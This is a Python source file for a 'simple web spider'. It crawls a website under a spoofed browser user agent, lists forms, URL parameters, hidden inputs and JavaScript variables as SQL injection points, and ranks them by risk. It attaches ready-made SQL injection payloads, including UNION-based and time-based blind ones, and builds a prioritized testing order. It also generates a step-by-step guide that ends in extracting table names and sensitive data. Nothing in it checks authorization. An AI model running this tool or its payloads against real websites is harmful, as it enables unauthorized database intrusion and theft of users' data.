"""
Simple Web Spider - Basic website crawling without external dependencies
"""

import requests
import re
import time
from typing import Dict, List, Any, Set
from urllib.parse import urljoin, urlparse, parse_qs
import logging

logger = logging.getLogger(__name__)

class SimpleWebSpider:
    """Simple web spider for basic website analysis"""
    
    def __init__(self, max_pages: int = 20, delay: float = 0.5):
        self.max_pages = max_pages
        self.delay = delay
        self.visited_urls: Set[str] = set()
        self.discovered_urls: Set[str] = set()
        self.forms: List[Dict[str, Any]] = []
        self.injection_points: List[Dict[str, Any]] = []
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36'
        })
    
    def crawl_website(self, base_url: str) -> Dict[str, Any]:
        """Crawl website and discover pages and injection points"""
        try:
            logger.info(f"Starting simple web spider crawl for {base_url}")
            
            # Initialize crawl
            self.visited_urls.clear()
            self.discovered_urls.clear()
            self.forms.clear()
            self.injection_points.clear()
            
            # Start crawling
            self._crawl_page(base_url)
            
            # Continue crawling discovered URLs
            while self.discovered_urls and len(self.visited_urls) < self.max_pages:
                url = self.discovered_urls.pop()
                if url not in self.visited_urls:
                    self._crawl_page(url)
                    time.sleep(self.delay)  # Rate limiting
            
            # Analyze injection points
            injection_analysis = self._analyze_injection_points()
            
            return {
                'base_url': base_url,
                'total_pages_crawled': len(self.visited_urls),
                'total_forms_found': len(self.forms),
                'total_injection_points': len(self.injection_points),
                'discovered_urls': list(self.visited_urls),
                'forms': self.forms,
                'injection_points': self.injection_points,
                'injection_analysis': injection_analysis,
                'crawl_summary': self._generate_crawl_summary()
            }
            
        except Exception as e:
            logger.error(f"Error crawling website: {e}")
            return {'error': str(e)}
    
    def _crawl_page(self, url: str) -> None:
        """Crawl a single page"""
        try:
            if url in self.visited_urls:
                return
            
            logger.info(f"Crawling page: {url}")
            response = self.session.get(url, timeout=10, allow_redirects=True)
            
            if response.status_code == 200:
                self.visited_urls.add(url)
                
                # Extract forms using regex
                page_forms = self._extract_forms_regex(response.text, url)
                self.forms.extend(page_forms)
                
                # Extract injection points
                page_injection_points = self._extract_injection_points(response.text, url)
                self.injection_points.extend(page_injection_points)
                
                # Extract links for further crawling
                self._extract_links_regex(response.text, url)
                
        except Exception as e:
            logger.error(f"Error crawling page {url}: {e}")
    
    def _extract_forms_regex(self, html: str, page_url: str) -> List[Dict[str, Any]]:
        """Extract forms using regex"""
        forms = []
        
        # Find all form tags
        form_pattern = r'<form[^>]*>(.*?)</form>'
        for form_match in re.finditer(form_pattern, html, re.IGNORECASE | re.DOTALL):
            form_html = form_match.group(0)
            form_data = {
                'page_url': page_url,
                'action': self._extract_attribute(form_html, 'action'),
                'method': self._extract_attribute(form_html, 'method', 'GET').upper(),
                'id': self._extract_attribute(form_html, 'id'),
                'inputs': [],
                'injection_risk': 'Low'
            }
            
            # Extract input fields
            input_pattern = r'<input[^>]*>'
            for input_match in re.finditer(input_pattern, form_html, re.IGNORECASE):
                input_html = input_match.group(0)
                input_data = {
                    'type': self._extract_attribute(input_html, 'type', 'text'),
                    'name': self._extract_attribute(input_html, 'name'),
                    'id': self._extract_attribute(input_html, 'id'),
                    'placeholder': self._extract_attribute(input_html, 'placeholder'),
                    'value': self._extract_attribute(input_html, 'value'),
                    'required': 'required' in input_html.lower(),
                    'injection_risk': self._assess_input_risk(input_html)
                }
                form_data['inputs'].append(input_data)
            
            # Assess form risk
            form_data['injection_risk'] = self._assess_form_risk(form_data)
            
            # Add full URL for action
            if form_data['action']:
                form_data['full_action_url'] = urljoin(page_url, form_data['action'])
            else:
                form_data['full_action_url'] = page_url
            
            forms.append(form_data)
        
        return forms
    
    def _extract_injection_points(self, html: str, page_url: str) -> List[Dict[str, Any]]:
        """Extract potential injection points"""
        injection_points = []
        
        # Check for URL parameters
        parsed_url = urlparse(page_url)
        if parsed_url.query:
            params = parse_qs(parsed_url.query)
            for param, values in params.items():
                injection_points.append({
                    'type': 'URL Parameter',
                    'page_url': page_url,
                    'parameter': param,
                    'value': values[0] if values else '',
                    'location': f"URL parameter: {param}",
                    'injection_risk': self._assess_parameter_risk(param, values[0] if values else ''),
                    'test_payloads': self._get_parameter_payloads(param)
                })
        
        # Check for hidden inputs
        hidden_pattern = r'<input[^>]*type=["\']hidden["\'][^>]*>'
        for hidden_match in re.finditer(hidden_pattern, html, re.IGNORECASE):
            hidden_html = hidden_match.group(0)
            name = self._extract_attribute(hidden_html, 'name')
            value = self._extract_attribute(hidden_html, 'value')
            if name and value:
                injection_points.append({
                    'type': 'Hidden Input',
                    'page_url': page_url,
                    'parameter': name,
                    'value': value,
                    'location': f"Hidden input: {name}",
                    'injection_risk': self._assess_parameter_risk(name, value),
                    'test_payloads': self._get_parameter_payloads(name)
                })
        
        # Check for JavaScript variables
        js_vars = re.findall(r'var\s+(\w+)\s*=\s*["\']([^"\']*)["\']', html)
        for var_name, var_value in js_vars:
            if any(keyword in var_value.lower() for keyword in ['id', 'user', 'name', 'email', 'search', 'query']):
                injection_points.append({
                    'type': 'JavaScript Variable',
                    'page_url': page_url,
                    'parameter': var_name,
                    'value': var_value,
                    'location': f"JavaScript variable: {var_name}",
                    'injection_risk': self._assess_parameter_risk(var_name, var_value),
                    'test_payloads': self._get_parameter_payloads(var_name)
                })
        
        return injection_points
    
    def _extract_links_regex(self, html: str, base_url: str) -> None:
        """Extract links using regex"""
        link_pattern = r'<a[^>]*href\s*=\s*["\']([^"\']*)["\'][^>]*>'
        for link_match in re.finditer(link_pattern, html, re.IGNORECASE):
            href = link_match.group(1)
            full_url = urljoin(base_url, href)
            
            # Only crawl same domain
            if self._is_same_domain(base_url, full_url):
                self.discovered_urls.add(full_url)
    
    def _extract_attribute(self, html: str, attr: str, default: str = '') -> str:
        """Extract attribute value from HTML tag"""
        pattern = rf'{attr}\s*=\s*["\']([^"\']*)["\']'
        match = re.search(pattern, html, re.IGNORECASE)
        return match.group(1) if match else default
    
    def _is_same_domain(self, base_url: str, url: str) -> bool:
        """Check if URL is from same domain"""
        try:
            base_domain = urlparse(base_url).netloc
            url_domain = urlparse(url).netloc
            return base_domain == url_domain
        except:
            return False
    
    def _assess_input_risk(self, input_html: str) -> str:
        """Assess injection risk for input field"""
        input_type = self._extract_attribute(input_html, 'type', 'text').lower()
        input_name = self._extract_attribute(input_html, 'name', '').lower()
        
        # High risk inputs
        if any(keyword in input_name for keyword in ['id', 'user', 'name', 'email', 'search', 'query', 'login', 'password']):
            return 'High'
        
        # Medium risk inputs
        if input_type in ['text', 'email', 'search']:
            return 'Medium'
        
        return 'Low'
    
    def _assess_form_risk(self, form_data: Dict[str, Any]) -> str:
        """Assess overall form injection risk"""
        high_risk_inputs = sum(1 for inp in form_data['inputs'] if inp['injection_risk'] == 'High')
        medium_risk_inputs = sum(1 for inp in form_data['inputs'] if inp['injection_risk'] == 'Medium')
        
        if high_risk_inputs > 0:
            return 'High'
        elif medium_risk_inputs > 1:
            return 'Medium'
        else:
            return 'Low'
    
    def _assess_parameter_risk(self, param_name: str, param_value: str) -> str:
        """Assess parameter injection risk"""
        param_lower = param_name.lower()
        
        # High risk parameters
        if any(keyword in param_lower for keyword in ['id', 'user', 'name', 'email', 'search', 'query', 'login', 'password', 'token', 'session']):
            return 'High'
        
        # Medium risk parameters
        if any(keyword in param_lower for keyword in ['page', 'limit', 'offset', 'sort', 'filter']):
            return 'Medium'
        
        return 'Low'
    
    def _get_parameter_payloads(self, param_name: str) -> List[str]:
        """Get specific payloads for parameter"""
        param_lower = param_name.lower()
        
        if any(keyword in param_lower for keyword in ['id', 'user', 'name']):
            return [
                "1' OR '1'='1",
                "1' UNION SELECT NULL--",
                "1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "1' OR 1=1#",
                "1' AND 1=1--"
            ]
        elif 'search' in param_lower or 'query' in param_lower:
            return [
                "' OR '1'='1",
                "' UNION SELECT NULL--",
                "' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--",
                "' OR 1=1#",
                "' AND 1=1--"
            ]
        else:
            return [
                "' OR '1'='1",
                "' UNION SELECT NULL--",
                "' OR 1=1#"
            ]
    
    def _analyze_injection_points(self) -> Dict[str, Any]:
        """Analyze all discovered injection points"""
        high_risk_points = [p for p in self.injection_points if p['injection_risk'] == 'High']
        medium_risk_points = [p for p in self.injection_points if p['injection_risk'] == 'Medium']
        
        # Group by page
        points_by_page = {}
        for point in self.injection_points:
            page = point['page_url']
            if page not in points_by_page:
                points_by_page[page] = []
            points_by_page[page].append(point)
        
        return {
            'total_points': len(self.injection_points),
            'high_risk_points': len(high_risk_points),
            'medium_risk_points': len(medium_risk_points),
            'points_by_page': points_by_page,
            'recommended_testing_order': self._get_testing_order(),
            'step_by_step_guide': self._generate_step_by_step_guide()
        }
    
    def _get_testing_order(self) -> List[Dict[str, Any]]:
        """Get recommended testing order for injection points"""
        testing_order = []
        
        # High risk points first
        high_risk_points = [p for p in self.injection_points if p['injection_risk'] == 'High']
        for point in high_risk_points:
            testing_order.append({
                'priority': 1,
                'page_url': point['page_url'],
                'parameter': point['parameter'],
                'type': point['type'],
                'reason': 'High risk parameter detected',
                'payloads': point['test_payloads'][:3]  # Top 3 payloads
            })
        
        # Medium risk points second
        medium_risk_points = [p for p in self.injection_points if p['injection_risk'] == 'Medium']
        for point in medium_risk_points:
            testing_order.append({
                'priority': 2,
                'page_url': point['page_url'],
                'parameter': point['parameter'],
                'type': point['type'],
                'reason': 'Medium risk parameter detected',
                'payloads': point['test_payloads'][:2]  # Top 2 payloads
            })
        
        return testing_order
    
    def _generate_step_by_step_guide(self) -> List[Dict[str, Any]]:
        """Generate step-by-step SQL injection guide"""
        return [
            {
                'step': 1,
                'title': 'Reconnaissance',
                'description': 'Identify all potential injection points',
                'action': f'Found {len(self.injection_points)} injection points across {len(self.visited_urls)} pages',
                'details': 'Use web spider to discover all forms, parameters, and input fields'
            },
            {
                'step': 2,
                'title': 'Parameter Analysis',
                'description': 'Analyze each parameter for injection potential',
                'action': 'Test each parameter with basic payloads',
                'details': 'Start with high-risk parameters like user IDs, search terms, and form inputs'
            },
            {
                'step': 3,
                'title': 'Basic Injection Testing',
                'description': 'Test basic SQL injection payloads',
                'action': 'Try payloads like \' OR \'1\'=\'1 and \' UNION SELECT NULL--',
                'details': 'Look for error messages, response time changes, or unexpected behavior'
            },
            {
                'step': 4,
                'title': 'Advanced Testing',
                'description': 'Test advanced injection techniques',
                'action': 'Try time-based blind injection and union-based attacks',
                'details': 'Use payloads like \' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- for time-based testing'
            },
            {
                'step': 5,
                'title': 'Data Extraction',
                'description': 'Extract sensitive data if injection is successful',
                'action': 'Use UNION SELECT to extract database information',
                'details': 'Try to extract table names, column names, and sensitive data'
            }
        ]
    
    def _generate_crawl_summary(self) -> Dict[str, Any]:
        """Generate crawl summary"""
        return {
            'pages_crawled': len(self.visited_urls),
            'forms_discovered': len(self.forms),
            'injection_points_found': len(self.injection_points),
            'high_risk_forms': len([f for f in self.forms if f['injection_risk'] == 'High']),
            'medium_risk_forms': len([f for f in self.forms if f['injection_risk'] == 'Medium']),
            'high_risk_parameters': len([p for p in self.injection_points if p['injection_risk'] == 'High']),
            'medium_risk_parameters': len([p for p in self.injection_points if p['injection_risk'] == 'Medium'])
        }
